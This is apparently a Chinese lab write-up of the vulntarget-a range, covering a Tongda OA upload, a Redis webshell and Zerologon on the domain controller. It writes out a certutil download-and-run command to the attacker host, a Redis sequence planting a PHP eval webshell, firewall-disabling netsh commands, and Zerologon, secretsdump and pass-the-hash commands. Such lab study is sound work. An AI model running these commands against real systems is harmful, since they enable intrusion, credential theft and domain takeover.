# 6-vulntarget-a

[TOC]

这一关是典型的三层递进内网：最外层是一台通达OA 站点，先用综合工具跑文件上传拿到入口机；入口机内网口扫出一台开了 6379 的 Redis，用未授权写 webshell 拿下第二台；第二台又带出一个新网段，最后在新网段里用 Zerologon 打域控。中间穿插了两层 Vshell 代理、反向连接改正向连接这几件事，算是把「多网段逐层推进」的流程走了一遍。

## 1 前期准备

这边我们依旧是用棉花糖在线靶场，我们开启环境，kali连一下VPN，拿到一个内网IP。

下图第一组两张截图分别是靶场环境页面和 Kali 连上 VPN 后拿到的内网地址，后面所有回连、监听都要用到这个 VPN 分配给攻击机的地址。

![image-20261228083429328](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228083429328.png)

![image-20261228083539119](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228083539119.png)

在Kali上进行一些操作的时候也会有不方便的时候，我们设置一下流量转发，让Windows也能够访问内网

下面这三张截图是流量转发的配置过程：把 Kali VPN 网卡上的流量转给 Windows 侧使用，这样 Windows 上的蚁剑、CS 客户端、Vshell 客户端都能直接连靶场网段，不必所有工具都挤在 Kali 里。

![image-20261228083652511](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228083652511.png)

![image-20261228083705170](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228083705170.png)

![image-20261228083916394](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228083916394.png)

到这里配置得差不多了，可以开启渗透环节了

## 2 外网打点：通达OA 拿下入口机

### 2.1 通达OA 综合利用工具探测

我们关注到前端页面是通达OA，我们启动一下通达OA综合利用工具

工具本质是先做指纹识别、确认版本，再把对应版本已知的文件上传、任意文件包含、信息泄露等漏洞 POC 汇总成一个列表，一键跑一遍。启动命令里指定了 Java 运行环境和工具 jar 包路径：

```
"C:\Program Files\Java\jre1.8.0_321\bin\java.exe" -jar D:\1桌面\工具.zip\工具\TongdaOATool_V1.3.jar
```

下图是工具跑起来后的主界面，左边是目标站点信息，右边是它识别出的可利用漏洞项。

![image-20261228084519465](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228084519465.png)

### 2.2 将外网靶机192.168.111.20上线蚁剑

存在任意文件上传漏洞，我们尝试一键getshell

下图是工具执行文件上传后的结果，提示马已经落到 Web 目录下，记录下访问路径即可。

![image-20261228084711769](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228084711769.png)

我们用蚁剑连接一下，密码是x，具体细节如上图

下图是蚁剑里新增的站点配置和连接后的目录列表，能看到 Web 目录结构，说明这颗钉子已经站稳了。

![image-20261228084849629](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228084849629.png)

### 2.3 同步上线CS和Vshell

既然我们都上线蚁剑了，那就也上线到Vshell和CS了，Vshell是一款比较新颖的C2工具，不易被查杀，CS则在域渗透中有很重要的功能

蚁剑适合落第一颗钉子和做文件管理，会话管理、后续横向和内网扫描还是要交给 C2。这里两个 C2 都上线：Vshell 先起，CS 随后。

先启动Vshell服务端，再去客户端创建监听器，找到一键上线命令，然后去受害机上执行

下图两张是 Vshell 服务端界面和客户端里创建监听器的过程，监听地址填靶场给攻击机的内网 IP。

![image-20261228085537910](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228085537910.png)

![image-20261228085625015](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228085625015.png)

```
certutil.exe -urlcache -split -f http://192.168.111.25:8084/swt C:\Users\Public\run.bat && C:\Users\Public\run.bat
```

`certutil -urlcache -split -f` 是 Windows 自带的下载命令，很多受限环境里没有 curl、wget，就用它把文件拉到本机；`-split` 表示拆分缓存文件，`-f` 强制下载。后面跟远程 URL 和本地保存路径，`&&` 把下载和执行串成一条：先把 Vshell 启动脚本 `run.bat` 下载到 `C:\Users\Public`，再立刻执行它。

然后我们去客户端管理这里就能看到受害机上线了，这一步算完成

下图是 Vshell 客户端会话列表，出现受害机说明回连成功。

![image-20261228085811664](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228085811664.png)

启动CS服务端，客户端连接，创建监听器，这里的地址要填棉花糖靶场给我们的内网IP192.168.111.25

CS 这边的流程和 Vshell 一致：起服务端、客户端连接、建监听器。监听器地址必须填攻击机在靶场网段里的地址（这里是 `192.168.111.25`），填错了木马会回连到一个目标不可达的地址，永远上不了线。

下图三张分别是 CS 服务端启动、客户端登录和监听器配置。

![image-20261228090127636](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228090127636.png)

![image-20261228090208024](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228090208024.png)

![image-20261228091126256](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228091126256.png)

生成木马后，我们通过现有的蚁剑上传到受害机，最后执行，等待一会儿上线CS

下图两张是上传后的木马和 Beacon 上线后的会话列表。

![image-20261228091241605](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228091241605.png)

![image-20261228091251112](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228091251112.png)

到这里已经成功上线CS和Vshell了

## 3 内网第一轮：10.0.20.98

### 3.1 在10.0.20.98上进行信息收集

我们还是照旧，先查找一下有没有明文密码，或者hash，但是看了一圈似乎没有什么关键收获

下图三张是在入口机上翻账号和凭据的过程：先看本地用户和组，再抓 hash、看内存里有没有明文，这一轮没有拿到可用的口令。

![image-20261228092045569](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228092045569.png)

![image-20261228092143079](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228092143079.png)

![image-20261228092247871](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228092247871.png)

再看一下当前同网段机器情况或者域主机的情况，用portscan扫描一下，这里默认扫描的端口不含6379，我们扩大一下范围

端口扫描默认列表一般只覆盖常见 Web、数据库、管理端口，Redis 的 6379 经常不在里面，所以要手动把端口范围加上，否则会漏掉。

下图两张是扫描配置和扫描结果，重点看开放了哪些端口、各属于哪台机器。

![image-20261228092539081](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228092539081.png)

![image-20261228093003495](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228093003495.png)

这里我们发现重要线索，10.0.20.99的6379和445端口开放，后面可得好好利用，同时我们拿到的受害机内网IP是10.0.20.98，我们可以搭建一下代理，方便后续利用

扫描结果里 `10.0.20.99` 同时开了 6379（Redis）和 445（SMB），是下一步的目标；当前受害机的内网口是 `10.0.20.98`，外网口是 `192.168.111.20`，两台机器先区分开，后面访问 99 要走代理。

### 3.2 利用Vshell搭建一层代理

下图三张是在 Vshell 里基于这台受害机开一层代理的配置，作用是把攻击机对 `10.0.20.0/24` 的访问经受害机转发出去，Kali 侧再用 proxychains4 走这个代理连目标。

![image-20261228093744246](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228093744246.png)

![image-20261228093923137](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228093923137.png)

![image-20261228094155580](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228094155580.png)

我们可以在Windows上访问10.0.20.98，看能不能访问，因为10.0.20.98和192.168.111.20本身就是同一台机器的两个IP，不过有一个只有内网能访问

下图是从 Windows 侧验证代理是否生效：能访问到 `10.0.20.98`，说明一层代理通了。这台机器双网卡，外网口 `111.20` 和内网口 `98` 指的是同一台，别当成两个目标。

![image-20261228094411012](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228094411012.png)

## 4 横向到 10.0.20.99（Redis 未授权）

### 4.1 Redis 未授权探测

我们现在拿到的是10.0.20.98（192.168.111.20），我们知道10.0.20.99这台机器的6379端口开放，我们深入利用一下，先确定有没有redis未授权漏洞，在此之前，记得把Kali上的代理（走自己IP的6666端口）搞好。

先把 Kali 侧代理（6666 端口）配好，后面所有连 99 的命令都经过 proxychains4 转发，从 98 这台受害机出去。

```
proxychains4 redis-cli -h 10.0.20.99
PING
keys *
```

`proxychains4` 前缀表示命令走前面搭的一层代理；`redis-cli -h` 指定 Redis 地址。进入交互后先 `PING`，返回 `PONG` 说明服务活着；再 `keys *`，能直接列出所有键值而不需要认证，就确认是未授权访问。

下图是探测结果，`PING` 返 `PONG`、`keys *` 能列出键，未授权实锤。

![image-20261228095651690](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228095651690.png)

### 4.2 找绝对路径并写入 webshell

这下确认有redis未授权，但是要写入webshell就要知道绝对路径，我们扫一下目录看能不能找到什么信息，我们扫描路径时发现有一个l.php，我们访问后发现这里面有绝对路径C:/phpStudy/PHPTutorial/WWW

未授权 Redis 写 webshell 的前提是知道 Web 目录的绝对路径，否则写出去的文件没人解析。所以先扫 Web 目录，从泄露的页面里找路径。

```
proxychains4 dirsearch -u http://10.0.20.99/
```

`dirsearch` 是目录爆破工具，经代理扫 99 的 Web 站点；下图两张是扫描过程和结果，其中 `l.php` 这个页面里泄露了 Web 根目录 `C:/phpStudy/PHPTutorial/WWW`。

![image-20261228100835466](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228100835466.png)

![image-20261228100908394](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228100908394.png)

既然知道了绝对路径，我们就直接写入webshell吧

写 shell 分四步：先 `CONFIG SET dir` 把 RDB 持久化目录指到 Web 根目录，再 `CONFIG SET dbfilename` 改存盘文件名，`SET` 把一句话木马作为值写进去，最后 `SAVE` 触发落盘。

```
CONFIG SET dir "C:/phpStudy/PHPTutorial/WWW"
CONFIG SET dbfilename shell.php
SET webshell "\r\n\r\n<?php @eval($_POST['cmd']);?>\r\n\r\n"
SAVE
```

`\r\n\r\n` 放在木马前后，是为了让 PHP 代码前后留空行，避免和 RDB 文件里残留的其他数据混在一起导致解析异常；`SAVE` 之后内容才真正写到磁盘。

下图是四条命令执行后的回显，四条都 OK。

![image-20261228101752669](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228101752669.png)

然后我们用蚁剑连接一下，发现连接成功

下图是蚁剑连上 99 的 Web 目录，第二台机器拿到。

![image-20261228101906245](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228101906245.png)

### 4.3 将10.0.20.99同步上线到CS和Vshell

我按照以前的上线方式一直不行，好像这次需要先关闭防火墙，那我们先关闭一下同时放行端口

前一台受害机一键上线能通，这台不行，先排查防火墙：Windows 防火墙默认会拦入站连接，C2 监听器端口如果没放行，木马执行了也连不回来。下面三条命令分别是查状态、放行指定端口、整体关闭防火墙：

```
#查看防火墙是否启动
netsh advfirewall show allprofiles

#放行某个端口
netsh advfirewall firewall add rule name='5555-tcp' dir=in action=allow protocol=TCP localport=5555 enable=yes

#关闭防火墙
netsh advfirewall set allprofiles state off

netsh advfirewall firewall add rule name="4444-TCP" dir=in action=allow protocol=TCP localport=4444 enable=yes


```

`show allprofiles` 看三个配置文件（域/专用/公用）的防火墙开关状态；`add rule` 新建一条入站规则，`dir=in` 是入站、`action=allow` 放行、`protocol=TCP localport=5555` 指定端口；`set allprofiles state off` 直接把三类配置文件的防火墙全关，靶场里图省事可以这么做，真实环境不建议。

下图两张是防火墙命令执行后的状态，端口已放行、防火墙已关闭。

![image-20261228103115641](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228103115641.png)

![image-20261228103749829](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228103749829.png)

我们先上线Vshell，还是和前面不一样，无法一键上线，只能生成木马通过蚁剑上传，然后由客户端主动正向连接

这台机器不出网，反向连接（受害机主动回连攻击机）走不通，改成正向连接：木马在受害机上监听端口，由攻击机客户端主动连过去。下图四张是 Vshell 生成木马、蚁剑上传和客户端正向连接上线的过程。

![image-20261228104145502](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228104145502.png)

![image-20261228104328882](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228104328882.png)

![image-20261228104429137](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228104429137.png)

![image-20261228104456022](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228104456022.png)

然后我们上线CS，这里也差不多，启动监听，生成木马上传，然后正向连接

CS 这边思路相同：建监听、生成木马、蚁剑上传，再由攻击机主动连。下图两张是 CS 监听器和木马配置。

![image-20261228105117326](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228105117326.png)

![image-20261228105154429](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228105154429.png)

上传后我们执行这个木马，等待攻击机主动连接，这也是应对不出网机器的一种方式

下图两张是木马执行后 CS 会话上线的结果。不出网机器就用正向连接或 SMB 命名管道中转，不依赖受害机能访问外网。

![image-20261228105331087](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228105331087.png)

![image-20261228105512725](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228105512725.png)

### 4.4 在10.0.20.99上面信息收集

我们依旧是找hash，抓取密码，扫描端口，查看IP等一些基础操作

下图是 99 上的基础收集结果：这台机器同样没拿到可用明文，先看网卡和已开放服务。

![image-20261228105946918](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228105946918.png)

我们发现这台机器有一个10.0.10.0网段的IP，我们扫描一下

关键是网卡信息里出现了 `10.0.10.0/24` 这个新网段，说明 99 又连着一层内网。下图三张是对这个网段的扫描结果，域控就在这个网段里。

![image-20261228110130703](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228110130703.png)

![image-20261228110420833](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228110420833.png)

![image-20261228110438463](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228110438463.png)

### 4.5 在Vshell搭建二层代理

我们在vshell处利用10.0.20.99这台主机进行隧道搭建，让Windows和Kali都能直接访问内网10.0.10.0/24这个网段

一层代理只能到 `10.0.20.0/24`，要继续访问 `10.0.10.0/24`，就得在 99 这台机器上再开一层隧道，形成二级链：攻击机 → 98 → 99 → 10.0.10.0/24。下图三张是二层代理的配置和验证。

![image-20261228111310401](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228111310401.png)

![image-20261228111454840](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228111454840.png)

![image-20261228111744246](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228111744246.png)

## 5 横向到域控：Zerologon

### 5.1 域控漏洞探测

到这里该收集的信息都收集了，明文密码是没有，hash有但是用处不大，所以这里我们尝试找一下域控有没有CVE漏洞，尝试利用一下，根据这个域控，我们测试一下有没有Zerologon 漏洞

没有明文、hash 又拿不到可直接复用的域管凭据，就换思路：看域控系统版本有没有已知漏洞。这台域控是 WIN2019，先测 Zerologon（CVE-2020-1472）：利用 Netlogon 认证协议里随机数空间的缺陷，先判断机器账户能否被空密钥认证。

```
proxychains4 python zerologon_tester.py WIN2019 10.0.10.110
```

tester 脚本两个参数依次是域控计算机名和 IP；经二层代理连过去。下图是探测结果，存在漏洞就会提示可利用。

![image-20261228113519354](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228113519354.png)

### 5.2 置空域密码并读取 hash

置空域密码

```
proxychains4 -q python3 cve-2020-1472-exploit.py WIN2019 10.0.10.110
```

确认漏洞后，利用脚本会把域控机器账户的密码置空，之后就能用空密码以该机器账户身份通过认证。下图是置空执行结果。

![image-20261228115402576](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228115402576.png)

读取hash

```
proxychains4 -q impacket-secretsdump -no-pass -just-dc 'vulntarget.com/WIN2019$@10.0.10.110'
这里读取到administrator的hash是c7c654da31ce51cbeecfef99e637be15，下面这条命令的hash由此而来

proxychains4 -q impacket-secretsdump -hashes :c7c654da31ce51cbeecfef99e637be15 'vulntarget.com/Administrator@10.0.10.110' | tee step3.txt

使用命令提取
grep -oP 'plain_password_hex:\K[0-9a-f]+' step3.txt > hexpass.txt

恢复域控密码
proxychains4 -q python3 restorepassword.py vulntarget.com/WIN2019@WIN2019 -target-ip 10.0.10.110 -hexpass "$(cat hexpass.txt)"

检查恢复情况
proxychains4 -q impacket-secretsdump -hashes :c7c654da31ce51cbeecfef99e637be15 -just-dc-ntlm 'vulntarget.com/Administrator@10.0.10.110' | grep 'WIN2019'


```

`secretsdump -no-pass -just-dc` 用空密码的机器账户直连域控，拉取域内 NTDS 里的账号 hash；拿到 administrator 的 hash 后，第二条 `-hashes :<hash>` 以 hash 传递方式再拉一次完整数据，`tee step3.txt` 同时存到文件。`grep -oP` 从文件里抽出 `plain_password_hex`（机器账户原始密码的十六进制形式），后面恢复域控密码要用。下图四张是 dump 结果、hex 提取和恢复校验过程。

![image-20261228115826439](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228115826439.png)

![image-20261228120349122](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228120349122.png)

![image-20261228120538290](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228120538290.png)

![image-20261228120651732](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228120651732.png)

### 5.3 恢复域控密码

Zerologon 把机器账户密码置空是破坏性操作，打完必须恢复：`restorepassword.py` 用前面抽出的 `hexpass.txt` 里的十六进制口令把域控机器账户密码还原回去；再用 secretsdump 校验一次，确认域控账号体系回到原状。这一步在真实环境里漏做会影响域内其他机器的认证，不能省略。

### 5.4 hash 登录域控读取 flag

最后一步，通过我们获取到的hash登录域控读取flag，flag是flag{d8e0961b214ff94e55115eea28cd9073}

```
proxychains4 -q impacket-wmiexec -codec gbk -hashes :c7c654da31ce51cbeecfef99e637be15 vulntarget.com/Administrator@10.0.10.110
```

`wmiexec` 经 WMI 拿半交互式 shell；`-hashes` 做 hash 传递，不需要明文密码；`-codec gbk` 指定中文编码，避免回显中文乱码。下图是登录后在域控上读到 flag。

![image-20261228120954503](https://cdn.jsdelivr.net/gh/eytfp/Bed/img/image-20261228120954503.png)

## 6 靶场总结

### 6.1 整条攻击链

| 阶段 | 关键动作 | 结果 |
| --- | --- | --- |
| 环境准备 | 棉花糖靶场开环境，Kali 挂 VPN，流量转发给 Windows | 攻击机拿到 `192.168.111.25`，两侧都能访问内网 |
| 外网打点 | 通达OA 综合工具跑文件上传漏洞 | 入口机 `192.168.111.20`（内网 `10.0.20.98`）上蚁剑 |
| 上 C2 | Vshell、CS 分别建监听器，木马经蚁剑上传执行 | 两个 C2 会话上线 |
| 第一轮收集 | 翻凭据、portscan（端口范围加上 6379） | 无可用口令；发现 `10.0.20.99` 开 6379、445 |
| 一层代理 | Vshell 基于 98 开代理 | 可访问 `10.0.20.0/24` |
| 打 99 | Redis 未授权探测，dirsearch 找路径，写 `shell.php` | 蚁剑连上 99 |
| 99 上线 | 放行端口/关防火墙，改正向连接上 Vshell、CS | 99 会话上线 |
| 第二轮收集 | 网卡与扫描 | 发现 `10.0.10.0/24` 新网段 |
| 二层代理 | 基于 99 再搭一层隧道 | 可访问域控所在网段 |
| 打域控 | Zerologon 探测 → 置空机器账户 → dump hash → 恢复密码 | 拿到 administrator hash |
| 收尾 | wmiexec hash 传递登录域控 | 读到 flag |

### 6.2 真正卡住的地方

- **端口扫描漏掉 6379。** 默认端口列表不含 Redis，一开始没扫到 99 的 Redis，是手动扩大范围才发现的。
- **99 一键上线不通。** 沿用前一台的反向连接方式一直不上线，先怀疑防火墙，放行端口、关掉防火墙之后才通；再往后改成正向连接，绕开不出网限制。
- **未授权写 shell 找不到路径。** Redis 连上了但不知道 Web 绝对路径，靠 dirsearch 扫目录、从 `l.php` 泄露的页面里拿到 `C:/phpStudy/PHPTutorial/WWW`。
- **层级链路容易混。** 98 和 99、一层和二层代理、外网口和内网口，多网卡机器反复出现，不记清楚哪台在哪层，扫目标时很容易打错。
- **域控漏洞选择。** 没有明文、hash 又不可用，只能往域控版本漏洞上想，这一步判断方向花了时间。

### 6.3 沉淀下来的经验

- **多网段要逐层搭代理。** 一层代理只能覆盖受害机所在网段，出现新网段就再搭一层，链路上逐级标注清楚，后续命令的代理前缀才不会错。
- **反向连不通先查两件事：防火墙和出网。** 入站被拦就放行端口或关防火墙；目标不出网就改正向连接、SMB 命名管道，不硬等反向回连。
- **Redis 未授权的利用前提是路径。** 未授权只解决了「能写」，写哪里由 Web 目录路径决定；路径泄露、phpStudy 目录结构、报错页都是找路径的入口。
- **端口清单要按业务补。** 扫内网不要只靠默认列表，Redis、SMB、数据库、管理端口按需加上，漏一个端口可能就漏掉一台目标。
- **Zerologon 流程不能断。** 探测 → 置空 → dump → 恢复，恢复这一步是必须的；机器账户密码被置空留在域里，会影响后续认证。
- **双网卡机器要做去重。** 外网口和内网口是同一台，记 IP 时同时记下所属网段，避免把一台机器当两个目标重复打。

### 6.4 后面想补的

- 通达OA 这个文件上传漏洞想抛开工具手工走一遍请求，看清楚上传点和落盘路径是怎么控制的。
- Redis 写 shell 除了写 PHP 一句话，想把写 SSH 公钥、写计划任务这几种路径都练一遍，对应不同系统和权限场景。
- 正向连接、SMB 命名管道、frp/ew 隧道想横向对比一遍，记录各自的落地痕迹和适用场景。
- Zerologon 想把 Netlogon 认证的缺陷原理再读一遍，不只是跑现成脚本；另外把 DCSync、黄金票据这两条拿域控凭据的路径也补一次。

